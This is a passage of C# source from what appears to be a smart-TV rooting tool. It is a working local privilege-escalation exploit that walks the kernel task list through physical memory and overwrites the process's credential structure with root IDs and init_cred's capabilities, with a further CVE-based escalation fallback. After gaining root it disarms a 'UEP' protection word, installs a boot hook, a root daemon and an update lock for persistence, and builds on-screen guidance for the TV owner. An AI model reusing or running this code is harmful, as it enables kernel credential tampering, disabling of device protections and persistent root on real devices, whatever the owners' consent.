                    S.Add("SPARSE=" + K.SparsememMode + " flag=0x" + K.SparsememFlag.ToString("x8") + " E=" + (K.Va2Pa != null ? K.Va2Pa.Length.ToString() : "0") + " hopIdx=" + hopIdx + " hopBase=0x" + hopBase.ToString("x8"));
                    string rcFull = "readcheck=" + (readCheck ? "OK" : "FAIL") + " ist.15c=0x" + sig15c.ToString("x8") + " tasks=0x" + tNext.ToString("x8") + "/0x" + tPrev.ToString("x8") + " nextPhys=" + nextPhysText + " hopPhys=" + hopPhysText + " naive=" + naiveText;
                    Say(rcFull);
                    S.Add("readcheck=" + (readCheck ? "OK" : "FAIL") + " nextPhys=" + nextPhysText + " hopPhys=" + hopPhysText);
                    string rawLine = "raw=na";
                    string linksLine = "links=na";
                    string linksFull = "links=na";
                    if (nextLow)
                    {
                        uint tp0 = K.Phys(tNext - variant.TasksOff, delta);
                        if (InsideRam(ranges, haveMem, tp0, 0x400))
                        {
                            string d0 = RawHex16(mem, tp0);
                            string d234 = RawHex16(mem, tp0 + variant.TasksOff);
                            string d3f0 = RawHex16(mem, tp0 + variant.CommOff);
                            string mm = (mem.LastMmapPtr == new IntPtr(-1) || mem.LastMmapPtr == IntPtr.Zero)
                                ? ("mmap=-1/e" + mem.LastMmapErrno)
                                : ("mmap=0x" + mem.LastMmapPtr.ToInt64().ToString("x") + "/e" + mem.LastMmapErrno);
                            rawLine = "raw0=" + d0 + " raw234=" + d234 + " raw3f0=" + d3f0 + " " + mm;
                        }
                        else rawLine = "raw=outside_ram(0x" + tp0.ToString("x8") + ")";
                        if (prevLow)
                        {
                            try
                            {
                                uint nextHeadPa = K.Phys(tNext, delta);
                                uint prevHeadPa = K.Phys(tPrev, delta);
                                uint prevTaskPa = K.Phys(tPrev - variant.TasksOff, delta);
                                if (InsideRam(ranges, haveMem, nextHeadPa, 8) && InsideRam(ranges, haveMem, prevHeadPa, 4) && InsideRam(ranges, haveMem, prevTaskPa + variant.CommOff, 16))
                                {
                                    uint nextPrev = mem.Read32(nextHeadPa + 4);
                                    uint prevNext = mem.Read32(prevHeadPa);
                                    string prevComm = ReadComm(mem, prevTaskPa + variant.CommOff);
                                    uint prevPid = mem.Read32(prevTaskPa + variant.PidOff);
                                    bool linksOk = (prevNext == headVirt && nextPrev == headVirt);
                                    string lk = (linksOk ? "OK" : "BAD");
                                    linksLine = linksOk ? "links=OK" : ("links=" + lk + " prevNext=0x" + prevNext.ToString("x8") + " head=0x" + headVirt.ToString("x8"));
                                    linksFull = "links=" + lk + " prevNext=0x" + prevNext.ToString("x8") + " nextPrev=0x" + nextPrev.ToString("x8") + " head=0x" + headVirt.ToString("x8") + " prevPhys=0x" + prevHeadPa.ToString("x8") + " prevTaskPhys=0x" + prevTaskPa.ToString("x8") + " prevComm=" + prevComm + " prevPid=" + prevPid;
                                }
                                else { linksLine = "links=skip(outside_ram)"; linksFull = linksLine; }
                            }
                            catch (Exception lex) { linksLine = "links=ERR " + lex.Message; linksFull = linksLine; }
                        }
                        else { linksLine = "links=skip(prev)"; linksFull = linksLine; }
                    }
                    string nodesDetail;
                    string nodesLine = ProbeOtherNodes(out nodesDetail);
                    Say(rawLine); Say(linksFull); Say(nodesDetail); Say(nodesLine);
                    S.Add(linksLine);
                    if (!nextLow)
                    {
                        SayPaMap(mem);
                        AuxProbes(S);
                        S.Add("RESULT NO-WRITE tasks.next not lowmem");
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    uint credVirt = 0, realCredVirt = 0; string taskComm = "";
                    bool found = false; string walkErr = ""; int guard = 0; uint foundPid = 0; string hopInfo = "";
                    uint nodeVirt = tNext;
                    while (nodeVirt != headVirt && guard++ < 8192)
                    {
                        if (!K.IsLowmem(nodeVirt) || (nodeVirt & 3u) != 0) { walkErr = "bad list ptr 0x" + nodeVirt.ToString("x8"); break; }
                        uint tVirt = nodeVirt - variant.TasksOff;
                        if (!K.IsLowmem(tVirt)) { walkErr = "bad task va 0x" + tVirt.ToString("x8"); break; }
                        uint tPhys = K.Phys(tVirt, delta);
                        if (!InsideRam(ranges, haveMem, tPhys, 0x400)) { walkErr = "task outside RAM 0x" + tPhys.ToString("x8"); break; }
                        byte[] cb = mem.ReadBytes(tPhys + variant.CommOff, 16);
                        int ci = 0; while (ci < 16 && cb[ci] != 0) ci++;
                        string c = Encoding.ASCII.GetString(cb, 0, ci);
                        if (guard == 1) hopInfo = "hop0=0x" + nodeVirt.ToString("x8") + " pa=0x" + K.Phys(nodeVirt, delta).ToString("x8") + " tphys=0x" + tPhys.ToString("x8") + " commhex=" + BitConverter.ToString(cb).Replace("-", "");
                        if (c == myComm)
                        {
                            uint cv = mem.Read32(tPhys + variant.CredOff);
                            uint rcv = mem.Read32(tPhys + variant.RealCredOff);
                            if (K.IsLowmem(cv) && cv == rcv)
                            {
                                uint cp = K.Phys(cv, delta);
                                if (InsideRam(ranges, haveMem, cp, 0x30))
                                {
                                    uint u = mem.Read32(cp + 4), gid = mem.Read32(cp + 8);
                                    uint eu = mem.Read32(cp + 0x14), eg = mem.Read32(cp + 0x18);
                                    if (u == myUid && gid == myGid && eu == myEuid && eg == myEgid)
                                    {
                                        taskComm = c; credVirt = cv; realCredVirt = rcv; found = true; foundPid = mem.Read32(tPhys + variant.PidOff); walkErr = ""; break;
                                    }
                                    walkErr = "cred mismatch u=" + u + ",g=" + gid + ",eu=" + eu + ",eg=" + eg;
                                }
                                else walkErr = "cred outside RAM cv=0x" + cv.ToString("x8");
                            }
                            else walkErr = "cred ptr invalid cv=0x" + cv.ToString("x8") + " rcv=0x" + rcv.ToString("x8");
                        }
                        uint nextPhys = K.Phys(nodeVirt, delta);
                        if (!InsideRam(ranges, haveMem, nextPhys, 4)) { walkErr = "next outside RAM 0x" + nextPhys.ToString("x8"); break; }
                        uint next = mem.Read32(nextPhys);
                        if (next == nodeVirt) { walkErr = "self-loop at 0x" + nodeVirt.ToString("x8"); break; }
                        nodeVirt = next;
                    }
                    if (found)
                    {
                        S.Add("taskOff=0x" + variant.TasksOff.ToString("x") + " comm=" + taskComm + " pid=" + foundPid);
                    }
                    else if (walkErr.Length == 0)
                    {
                        walkErr = "no comm+cred match walked=" + guard;
                    }
                    if (!found)
                    {
                        // The forward walk can stop at a task_struct whose linear VA->PA lands on a
                        // page that reads back zeros (X22UD 1722.0: tasks.next 0xE7840234 ->
                        // PA 0x47840234 zeros while 0xC08A7140 and our own task still read fine).
                        // init_task.tasks.prev is the newest task, which lives in the low-PA region
                        // we can already read, and its comm/pid are our own, so walk backwards from
                        // there instead of giving up. Read-only until the cred checks below pass.
                        // Skipped when PidOff is unknown (NKLD-0090): without a pid check the
                        // comm+uid fingerprint could also match a peer instance's cred.
                        uint anchor = tPrev;
                        int back = 0;
                        var backDiag = new StringBuilder();
                        if (variant.PidOff == 0u) backDiag.Append(" skip(pidoff0)");
                        while (variant.PidOff != 0u && back++ < 64 && anchor != 0u)
                        {
                            if (!K.IsLowmem(anchor) || (anchor & 3u) != 0u) { backDiag.Append(" badptr=0x").Append(anchor.ToString("x8")); break; }
                            uint tv = anchor - variant.TasksOff;
                            if (!K.IsLowmem(tv)) { backDiag.Append(" badtaskva").Append(back).Append("=0x").Append(tv.ToString("x8")); break; }
                            uint tp = K.Phys(tv, delta);
                            if (!InsideRam(ranges, haveMem, tp, (int)variant.CommOff + 16)) { backDiag.Append(" oob").Append(back).Append("=0x").Append(tp.ToString("x8")); break; }
                            byte[] cb2;
                            try { cb2 = mem.ReadBytes(tp + variant.CommOff, 16); } catch { backDiag.Append(" err").Append(back); break; }
                            int ci2 = 0; while (ci2 < 16 && cb2[ci2] != 0) ci2++;
                            if (ci2 == 0) { backDiag.Append(" zeropage").Append(back).Append("=0x").Append(tp.ToString("x8")); break; }
                            string c2 = Encoding.ASCII.GetString(cb2, 0, ci2);
                            if (c2 == myComm)
                            {
                                try
                                {
                                    uint pv2 = mem.Read32(tp + variant.PidOff);
                                    uint cv2 = mem.Read32(tp + variant.CredOff);
                                    uint rcv2 = mem.Read32(tp + variant.RealCredOff);
                                    if (pv2 == myPid && K.IsLowmem(cv2) && cv2 == rcv2)
                                    {
                                        uint cp2 = K.Phys(cv2, delta);
                                        if (InsideRam(ranges, haveMem, cp2, 0x30))
                                        {
                                            uint u2 = mem.Read32(cp2 + 4), g2 = mem.Read32(cp2 + 8);
                                            uint eu2 = mem.Read32(cp2 + 0x14), eg2 = mem.Read32(cp2 + 0x18);
                                            if (u2 == myUid && g2 == myGid && eu2 == myEuid && eg2 == myEgid)
                                            {
                                                credVirt = cv2; realCredVirt = rcv2; taskComm = c2; found = true; foundPid = pv2; walkErr = "";
                                                Say("selfanchor=hit hop=" + back + " task=0x" + tv.ToString("x8") + " phys=0x" + tp.ToString("x8") + " cred=0x" + cv2.ToString("x8") + " credPhys=0x" + cp2.ToString("x8"));
                                                S.Add("selfanchor=hit hop=" + back + " task=0x" + tv.ToString("x8") + " cred=0x" + cv2.ToString("x8"));
                                                break;
                                            }
                                            backDiag.Append(" selfcred=").Append(u2).Append('/').Append(g2);
                                        }
                                        else backDiag.Append(" selfcred-oob=0x").Append(cp2.ToString("x8"));
                                    }
                                    else backDiag.Append(" selfpid=").Append(pv2).Append(" cred=0x").Append(cv2.ToString("x8"));
                                }
                                catch (Exception aex) { backDiag.Append(" selfread=").Append(aex.GetType().Name); }
                            }
                            uint prevPtr;
                            try { prevPtr = mem.Read32(tp + variant.TasksOff + 4); } catch { break; }
                            if (prevPtr == anchor) break;
                            anchor = prevPtr;
                        }
                        if (!found) Say("selfanchor=miss" + backDiag.ToString());
                    }
                    if (!found)
                    {
                        Say("walk " + walkErr + " " + hopInfo);
                        SayPaMap(mem);
                        AuxProbes(S);
                        S.Add("RESULT NO-WRITE task not found (" + (walkErr.Length > 0 ? walkErr : ("walked=" + guard)) + ")");
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    if (!K.IsLowmem(credVirt) || credVirt != realCredVirt)
                    {
                        S.Add("RESULT NO-WRITE cred pointer check failed");
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    uint credPhys = K.Phys(credVirt, delta);
                    uint cUid = mem.Read32(credPhys + 4), cGid = mem.Read32(credPhys + 8);
                    uint cEuid = mem.Read32(credPhys + 0x14), cEgid = mem.Read32(credPhys + 0x18);
                    if (cUid != myUid || cGid != myGid || cEuid != myEuid || cEgid != myEgid)
                    {
                        S.Add("RESULT NO-WRITE cred sanity failed");
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    uint initCredPhys = K.Phys(variant.InitCred, delta);
                    uint icUid = mem.Read32(initCredPhys + 4), icGid = mem.Read32(initCredPhys + 8);
                    byte[] caps = mem.ReadBytes(initCredPhys + K.CRED_CAPS_OFF, K.CAPS_LEN);
                    byte[] expectedCaps = { 0xff,0xff,0xff,0xff,0x3f,0,0,0, 0xff,0xff,0xff,0xff,0x3f,0,0,0, 0xff,0xff,0xff,0xff,0x3f,0,0,0, 0,0,0,0,0,0,0,0 };
                    bool capsPattern = true;
                    for (int i = 0; i < K.CAPS_LEN; i++) if (caps[i] != expectedCaps[i]) { capsPattern = false; break; }
                    if (icUid != 0u || icGid != 0u || !capsPattern)
                    {
                        S.Add("RESULT NO-WRITE init_cred sanity failed");
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    mem.WriteBytes(credPhys + K.CRED_UID_OFF, new byte[K.CRED_UID_LEN], K.CRED_UID_LEN);
                    mem.WriteBytes(credPhys + K.CRED_CAPS_OFF, caps, K.CAPS_LEN);
                    uint aUid = mem.Read32(credPhys + 4), aGid = mem.Read32(credPhys + 8);
                    uint aSuid = mem.Read32(credPhys + 0xc), aSgid = mem.Read32(credPhys + 0x10);
                    uint aEuid = mem.Read32(credPhys + 0x14), aEgid = mem.Read32(credPhys + 0x18), aFsgid = mem.Read32(credPhys + 0x20);
                    byte[] capsAfter = mem.ReadBytes(credPhys + K.CRED_CAPS_OFF, K.CAPS_LEN);
                    bool capsSame = true;
                    for (int i = 0; i < K.CAPS_LEN; i++) if (capsAfter[i] != caps[i]) { capsSame = false; break; }
                    uint nowUid = Native.getuid(), nowEuid = Native.geteuid(), nowGid = Native.getgid(), nowEgid = Native.getegid();
                    bool ok = aUid == 0u && aGid == 0u && aSuid == 0u && aSgid == 0u && aEuid == 0u && aEgid == 0u && aFsgid == 0u && capsSame
                              && nowUid == 0u && nowEuid == 0u && nowGid == 0u && nowEgid == 0u;
                    if (!ok && isAlsa && variant.Name == "PTMU-1722.1")
                    {
                        Say("alsa write readback: aUid=" + aUid + " aEuid=" + aEuid + " capsSame=" + capsSame + " getuid=" + nowUid);
                        bool escRoot = false;
                        string esc;
                        try { esc = RunCveEscalate(mem, delta, credPhys, caps, out escRoot); }
                        catch (Exception ex) { esc = "ERR " + ex.GetType().Name + ": " + ex.Message; escRoot = false; }
                        Say("escalate: " + esc);
                        S.Add("ESC " + esc);
                        if (escRoot)
                        {
                            mem.FlushMap();
                            aUid = mem.Read32(credPhys + 4); aGid = mem.Read32(credPhys + 8);
                            aEuid = mem.Read32(credPhys + 0x14); aEgid = mem.Read32(credPhys + 0x18);
                            nowUid = Native.getuid(); nowEuid = Native.geteuid(); nowGid = Native.getgid(); nowEgid = Native.getegid();
                            ok = aUid == 0u && aGid == 0u && aEuid == 0u && aEgid == 0u && nowUid == 0u && nowEuid == 0u && nowGid == 0u && nowEgid == 0u;
                        }
                    }
                    S.Add("ROOT=" + (ok ? "YES" : "NO") + " getuid=" + nowUid + " geteuid=" + nowEuid + " getgid=" + nowGid + " getegid=" + nowEgid);
                    Say("ROOT=" + (ok ? "YES" : "NO")); Say("ROOT_SOURCE=" + (ServiceMode ? "SERVICE" : "UI"));
                    if (!ok) { SayPaMap(mem); DumpKernelBestEffort(mem, basePhys); AuxProbes(S); }
                    try
                    {
                        string col = Collector.Run(mem, delta, variant, Log.ToString(), string.Join(" | ", S.ToArray()));
                        Say("collect: " + col);
                        S.Add("COLLECT " + col);
                    }
                    catch (Exception cex) { Say("collect ERR " + cex.GetType().Name + ": " + cex.Message); S.Add("COLLECT=ERR:" + cex.GetType().Name); }
                    string bm2 = Persist.ReadBootMark();
                    if (bm2 != bootMark && !bm2.StartsWith("none")) S[1] = "BOOTMARK=" + bm2;
                    if (!ok)
                    {
                        S.Add("RESULT NO-WRITE root verification failed");
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    if (variant.Name == "PTML-1740.0")
                    {
                        S.Add("MONITOR_ROOT=YES (persistence install skipped; collect-only)");
                        string ndm = NetDiag();
                        S.Add(ndm);
                        ScreenText = string.Join(" | ", S.ToArray());
                        Say("monitor root achieved; skipping persistence install");
                        return Log.ToString();
                    }
#if !RESTORE
                    // Root is ours and the hook/daemon install comes next: the one moment the UEP word is
                    // disarmed. Collect-only, monitor and failed walks returned above, the restore build
                    // never writes it, and a refusal here must not cost the root we already have.
                    string uepLine = DisarmUep(mem, variant, delta);
                    S.Add(uepLine); Say(uepLine);
                    if (ServiceMode)
                    {
                        try { mem.Dispose(); } catch { }
                        string shr;
                        try { shr = Persist.Install(); } catch (Exception ex) { shr = "HOOK=ERROR " + ex.GetType().Name + ": " + ex.Message; }
                        S.Add(shr); Say("persist result: " + shr);
                        string sdr;
                        try { sdr = Persist.InstallDaemon(); } catch (Exception ex) { sdr = "DAEMON=ERROR " + ex.GetType().Name + ": " + ex.Message; }
                        S.Add(sdr); Say(sdr);
                        S.Add("SERVICE=physmap-svc root=" + (ok ? "YES" : "NO")); Say("SERVICE=physmap-svc root=" + (ok ? "YES" : "NO"));
                        try { string ndsvc = NetDiag(); S.Add("SVC " + ndsvc); } catch { }
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    try { RunR12Probe(mem, variant, delta); S.Add("R12=probe written /opt/usr/media/vprobe/r12-probe.txt"); }
                    catch (Exception ex) { S.Add("R12=ERROR " + ex.GetType().Name + ": " + ex.Message); }
                    try { mem.Dispose(); } catch { }
#endif
                    string r;
                    bool daemonOk = false;
#if RESTORE
                    try { r = Persist.Restore(); } catch (Exception ex) { r = "RESTORE=ERROR " + ex.GetType().Name + ": " + ex.Message; }
#else
                    try { r = Persist.Install(); } catch (Exception ex) { r = "HOOK=ERROR " + ex.GetType().Name + ": " + ex.Message; }
                    string dr;
                    try { dr = Persist.InstallDaemon(); } catch (Exception ex) { dr = "DAEMON=ERROR " + ex.GetType().Name + ": " + ex.Message; }
                    S.Add(dr);
                    Say(dr);
                    daemonOk = dr.StartsWith("DAEMON=INSTALLED");
                    if (daemonOk)
                    {
                        try
                        {
                            int drc = Native.system(Persist.StartDaemonCmd());
                            Say("daemon start system rc=" + drc);
                            if (drc != 0) daemonOk = false;
                        }
                        catch { daemonOk = false; }
                    }
#endif
                    S.Add(r);
                    Say("persist result: " + r);
                    if (!bootMark.StartsWith("PERSIST_BOOT_OK"))
                    {
                        string diag = Persist.RunDiag();
                        S.Add(diag);
                        Say(diag);
                    }
#if RESTORE
                    S.Add("AGENT=none (restore)");
#else
                    if (daemonOk) { S.Add("AGENT=DAEMON"); Say("AGENT=DAEMON"); Say("daemon started"); }
                    else { S.Add("AGENT=STARTING"); Agent.Start(); Say("agent thread started"); }
                    string nd = NetDiag();
                    S.Add(nd);
                    Say(nd);
                    PhysProbeOnce(S);
#endif
                    ScreenText = string.Join(" | ", S.ToArray());
                    return Log.ToString();
                }
            }
            catch (Exception e)
            {
                S.Add("RESULT ERROR " + e.GetType().Name + ": " + e.Message);
                ScreenText = string.Join(" | ", S.ToArray());
                Say("RESULT ERROR " + e.GetType().Name + ": " + e.Message);
                Say("exception: " + e);
                return Log.ToString();
            }
        }

        private static string ErrTag(Exception e)
        {
            if (e is UnauthorizedAccessException) return "EACCES";
            if (e is DirectoryNotFoundException) return "ENOENT";
            if (e is IOException) return "EIO";
            return e.GetType().Name;
        }
        internal static string SaveReportCopies(string report)
        {
            string[] dirs = { "/opt/usr/home/owner/content/Documents", "/opt/usr/home/owner/content/Downloads", "/opt/usr/media/vprobe" };
            string[] tags = { "doc", "dl", "med" };
            string[] cve = { "RESULT_fulla", "RESULT_fullb", "out.txt" };
            var sb = new StringBuilder();
            for (int i = 0; i < dirs.Length; i++)
            {
                string status;
                try
                {
                    string d = dirs[i];
                    if (i == 2 && !Directory.Exists(d)) Directory.CreateDirectory(d);
                    File.WriteAllText(d + "/vetro-physmap-persist.txt", report);
                    try
                    {
                        string sr = null;
                        foreach (string sp in new[] { "/opt/usr/home/owner/share/vetro-physmap-svc-report.txt", "/tmp/vetro-physmap-svc-report.txt" })
                            if (File.Exists(sp)) { sr = File.ReadAllText(sp); break; }
                        if (sr != null)
                        {
                            File.WriteAllText(d + "/vetro-physmap-svc-report.txt", sr);
                            if (i == 2) File.WriteAllText("/opt/usr/media/vprobe/physmap-svc-report.txt", sr);
                        }
                    }
                    catch { }
                    if (i == 2)
                    {
                        try
                        {
                            string svp = "/opt/usr/media/vprobe/physmap-svc-report.txt";
                            if (!File.Exists(svp)) File.WriteAllText(svp, "");
                            Native.chmod(svp, 438);
                        }
                        catch { }
                    }
                    for (int j = 0; j < cve.Length; j++)
                    {
                        try
                        {
                            string src = WorkDir + "/" + cve[j];
                            if (File.Exists(src)) File.Copy(src, d + "/vetro-" + cve[j] + ".txt", true);
                        }
                        catch { }
                    }
                    status = "ok";
                }
                catch (Exception e) { status = ErrTag(e); }
                if (i > 0) sb.Append(" ");
                sb.Append(tags[i]).Append("=").Append(status);
            }
            return sb.ToString();
        }


        // One page per state: header, state lines, NEXT, then the download block.
        // Markers are ASCII so every TV font draws them the same: [OK] done, [--] missing, [!!] broken.
        internal static string ScreenGuide(string report, bool restore, string httpInfo, string keyStatus)
        {
            string fw = "", model = "", variant = "";
            try { fw = ReadPrdInfoValue("Version"); } catch { }
            try { model = PrdModel(); } catch { }
            try { variant = VariantName; } catch { }
            if (fw.Length == 0) fw = "unknown";
            if (model.Length == 0) model = "unknown";
            if (variant.Length == 0) variant = "unknown";

            bool fatal = report.StartsWith("VPPP FATAL", StringComparison.Ordinal);
            bool unsupported = report.IndexOf("unsupported firmware", StringComparison.OrdinalIgnoreCase) >= 0
                || report.IndexOf("UNSUPPORTED-FIRMWARE", StringComparison.Ordinal) >= 0;

            List<string> L = new List<string>();
            L.Add("VETRO ROOT COMPANION " + BuildVersion + (restore ? " - RESTORE" : ""));
            L.Add(fw + " - " + model + " - " + variant);
            L.Add("");
            if (fatal) PageFatal(L, report);
            else if (unsupported) PageUnsupported(L);
            else if (restore) PageRestore(L, report);
            else PageState(L, report, fw);
            PageDownloads(L, httpInfo, keyStatus);
            return string.Join("\n", L.ToArray());
        }

        private static string Mark(bool ok, string text)
        {
            return (ok ? "[OK] " : "[--] ") + text;
        }

        // One report line, one short screen line: the full string stays in the report file.
        private static string ClipLine(string s, int max)
        {
            if (s == null) return "";
            s = s.Replace("\r", " ").Replace("\n", " ").Trim();
            if (s.Length > max) s = s.Substring(0, max) + "...";
            return s;
        }

        // The first failed step as the report wrote it, so screen and file name the same reason.
        private static string FirstResultLine(string report)
        {
            // A walk that throws writes "exception:"; a walked-out failure writes "RESULT NO-…"; a crash in
            // the payload writes "RESULT ERROR …". Whichever came first is the line to show: the page used
            // to look for RESULT NO- only, so the state that needs a sentence most showed none.
            int at = report.IndexOf("RESULT NO-", StringComparison.Ordinal);
            int err = report.IndexOf("RESULT ERROR ", StringComparison.Ordinal);
            if (err >= 0 && (at < 0 || err < at)) at = err;
            int exc = report.IndexOf("exception: ", StringComparison.Ordinal);
            if (exc >= 0 && (at < 0 || exc < at)) at = exc;
            if (at < 0) return "";
            int end = report.IndexOf('\n', at);
            if (end < 0) end = report.Length;
            string line = report.Substring(at, end - at);
            // A TV line has room for one sentence: drop the tag and the exception's type, keep the reason.
            if (line.StartsWith("exception: ", StringComparison.Ordinal)) line = line.Substring("exception: ".Length);
            int typeEnd = line.IndexOf("Exception: ", StringComparison.Ordinal);
            if (typeEnd >= 0 && typeEnd < 60) line = line.Substring(typeEnd + "Exception: ".Length);
            return ClipLine(line, 130);
        }

        // The value of the first line that starts with key, so one report line maps to one screen row.
        private static string ReportValue(string report, string key)
        {
            int at = report.IndexOf(key, StringComparison.Ordinal);
            if (at < 0) return "";
            int start = at + key.Length;
            int end = report.IndexOf('\n', start);
            if (end < 0) end = report.Length;
            return report.Substring(start, end - start).Trim();
        }

        // DISARMED rows read "UEP=OFF (0x...)" or "UEP=ALREADY-OFF"; SKIP and FAIL mean the word is still armed.
        private static string UepRow(string report)
        {
            string v = ReportValue(report, "UEP=");
            if (v.Length == 0) return "";
            if (v == "ALREADY-OFF" || v.StartsWith("OFF (0x", StringComparison.Ordinal)) return Mark(true, "UEP disarmed");
            string detail = v;
            if (v.StartsWith("FAIL ", StringComparison.Ordinal) || v.StartsWith("SKIP ", StringComparison.Ordinal))
                detail = v.Substring(5);
            if (detail.StartsWith("(", StringComparison.Ordinal)) detail = detail.Substring(1);
            if (detail.EndsWith(")", StringComparison.Ordinal)) detail = detail.Substring(0, detail.Length - 1);
            return Mark(false, "UEP still armed (" + ClipLine(detail, 60) + ")");
        }

        // FileServer.Start answers "HTTP <url>" with an optional loopback note; anything else means no server.
        private static string ServerUrl(string httpInfo, out bool loopback)
        {
            loopback = false;
            if (string.IsNullOrEmpty(httpInfo)) return "";
            if (!httpInfo.StartsWith("HTTP http://", StringComparison.Ordinal)) return "";
            string url = httpInfo.Substring(5);
            if (url.EndsWith(" (loopback)", StringComparison.Ordinal))
            {
                loopback = true;
                url = url.Substring(0, url.Length - " (loopback)".Length);
            }
            if (!url.EndsWith("/", StringComparison.Ordinal)) url += "/";
            return url;
        }

        private static void PageState(List<string> L, string report, string fw)
        {
            bool rootHook = report.IndexOf("ROOT=BOOT-HOOK", StringComparison.Ordinal) >= 0;
            bool rootCve = report.IndexOf("ROOT=YES", StringComparison.Ordinal) >= 0;
            bool rootAlready = report.IndexOf("ROOT=ALREADY", StringComparison.Ordinal) >= 0;
            bool live = Persist.LiveRootDaemon();
            bool rootExisting = (rootAlready || live) && !rootCve && !rootHook;
            bool rootYes = rootHook || rootCve || rootAlready || live;
            bool collectOnly = Regex.IsMatch(fw ?? "", @"^T-PTMLWWC-1740\.", RegexOptions.IgnoreCase);
            bool hookFile = false, daemonFile = false;
            try
            {
                string hookPath = File.Exists(Persist.HOOK_FILE) ? Persist.HOOK_FILE : Persist.HOOK;
                hookFile = File.Exists(hookPath) && File.ReadAllText(hookPath).IndexOf(Persist.MARK, StringComparison.Ordinal) >= 0;
                daemonFile = File.Exists(Persist.DAEMON) && File.Exists(Persist.HOOK_DAEMON);
            }
            catch { }
            // Two sources for the service app: the installed app dir, or the service build stamping the report.
            bool svcApp = false;
            try { svcApp = Directory.Exists("/opt/usr/apps/org.vetro.physmap.svc"); } catch { }
            bool svc = svcApp || report.IndexOf("SERVICE=physmap-svc", StringComparison.Ordinal) >= 0;
            // The unit counts come from RunDiag, so the update-lock row exists only when that ran.
            bool units = report.IndexOf("athub en=", StringComparison.Ordinal) >= 0;
            bool lockChained = report.IndexOf("vetro-update-lock", StringComparison.Ordinal) >= 0;

            string how = rootHook ? "from the boot hook"
                : (rootCve ? "started by this app" : (rootAlready || live ? "existing root agent" : "not active"));
            L.Add(Mark(rootYes, "Root access - " + how));
            if (!hookFile) L.Add(Mark(false, collectOnly ? "Boot hook not installed (monitor-only firmware)" : "Boot hook not installed"));
            else L.Add(Mark(true, rootHook ? "Boot hook installed and running" : "Boot hook installed, not yet proven"));
            L.Add(Mark(daemonFile, daemonFile ? "Root agent files installed" : "Root agent files not installed"));
            L.Add(Mark(svc, svc ? "Companion background part installed" : "Companion background part not installed"));
            if (units) L.Add(Mark(lockChained, lockChained ? "Update lock chained" : "Update lock not chained"));
            // Only a run that reached the real root path carries a UEP line; older reports get no row at all.
            string uepRow = UepRow(report);
            if (uepRow.Length > 0) L.Add(uepRow);

            L.Add("");
            L.Add("NEXT");
            if (rootHook)
            {
                L.Add("Nothing to do. Root starts by itself at every boot.");
                L.Add("Close this app and open Vetro.");
                return;
            }
            if (collectOnly && rootYes)
            {
                L.Add("Monitor-only firmware: root lasts only while this app stays open.");
                L.Add("Keep it open for Vetro now; nothing stays installed once you close it.");
                return;
            }
            if (rootExisting && (!hookFile || !daemonFile))
            {
                // An existing agent is not proof that this run installed persistence. Do not send the owner
                // through a cold boot (or uninstall the agent) when the boot files were not verified.
                L.Add("Root is already active; this run did not need to escalate.");
                L.Add("No cold reboot is requested for the existing agent. Close this app and open Vetro.");
                L.Add("Companion persistence was not verified (boot hook or agent files missing). If root must survive a reboot, download bundle.zip below and send it to Vetro.");
                return;
            }
            if (rootYes)
            {
                // Root came from this run, or persistence is installed but its boot path is unproven: only a cold boot tests it.
                L.Add("COLD REBOOT REQUIRED");
                L.Add("1. Leave this app open until it says the files are installed.");
                L.Add("2. Unplug the TV from the wall, wait 10 seconds, plug it back in. A normal restart is not enough.");
                L.Add("3. Open Vetro; root appears by itself within a minute and this app is only needed again if it does not.");
                return;
            }
            string failLine = FirstResultLine(report);
            if (failLine.Length > 0)
            {
                // Running it again is not an instruction when the same page error will come back: say what
                // stopped, and send the person to the file that carries the detail.
                L.Add("Root did not start on this TV. Nothing you did caused this.");
                L.Add("[!!] " + failLine);
                L.Add("Download bundle.zip below and send it to Vetro: About, then Add your TV.");
                return;
            }
            L.Add("Open Vetro once (it starts the service this app talks to), then come back here.");
        }

        private static void PageRestore(List<string> L, string report)
        {
            bool ok = report.IndexOf("RESTORE=OK", StringComparison.Ordinal) >= 0;
            bool nothing = report.IndexOf("RESTORE=NOT-OUR-HOOK", StringComparison.Ordinal) >= 0
                || report.IndexOf("RESTORE=NO-FILE", StringComparison.Ordinal) >= 0
                || report.IndexOf("RESTORE=NO-BACKUP", StringComparison.Ordinal) >= 0;
            if (ok)
            {
                if (report.IndexOf("RESTORE=OK other-hooks", StringComparison.Ordinal) >= 0)
                {
                    L.Add(Mark(true, "Boot hook file removed; other hook files remain"));
                }
                else
                {
                    L.Add(Mark(true, "Boot hook removed, vendor script back in place"));
                }
                L.Add(Mark(true, "Root agent files removed"));
            }
            else if (nothing) L.Add(Mark(false, "Nothing to restore: no Vetro boot hook is installed"));
            else L.Add("[!!] Restore could not be verified");
            L.Add("");
            L.Add("NEXT");
            if (ok) L.Add("Reboot the TV to finish.");
            else if (!nothing) L.Add("Reboot the TV and run the restore once more.");
            L.Add("Uninstall \"Vetro Root Companion\" when you no longer need it.");
        }

        private static void PageUnsupported(List<string> L)
        {
            L.Add("[!!] Unsupported firmware: this build does not touch it");
            L.Add(Mark(false, "Root access - not attempted"));
            L.Add(Mark(false, "Boot hook not installed"));
            L.Add("");
            L.Add("NEXT");
            L.Add("Nothing was changed on this TV.");
            L.Add("This firmware is not one Vetro knows yet. Download bundle.zip below and send it to Vetro: About, then Add your TV.");
        }

        private static void PageFatal(List<string> L, string report)
        {
            int end = report.IndexOf('\n');
            string what = end > 0 ? report.Substring(0, end) : report;
            if (what.StartsWith("VPPP FATAL", StringComparison.Ordinal))
                what = "Unexpected error:" + what.Substring("VPPP FATAL".Length);
            L.Add("[!!] " + ClipLine(what, 160));
            L.Add("");
            L.Add("NEXT");
            L.Add("Nothing you did caused this, and a reboot will not change it.");
                L.Add("Download bundle.zip below and send it to Vetro: About, then Add your TV.");
            L.Add("Details: /vetro-physmap-persist.txt and Documents/vetro-physmap-persist.txt.");
        }

        private static void PageDownloads(List<string> L, string httpInfo, string keyStatus)
        {
            L.Add("");
            L.Add("DIAGNOSTICS");
            bool loopback;
            string url = ServerUrl(httpInfo, out loopback);
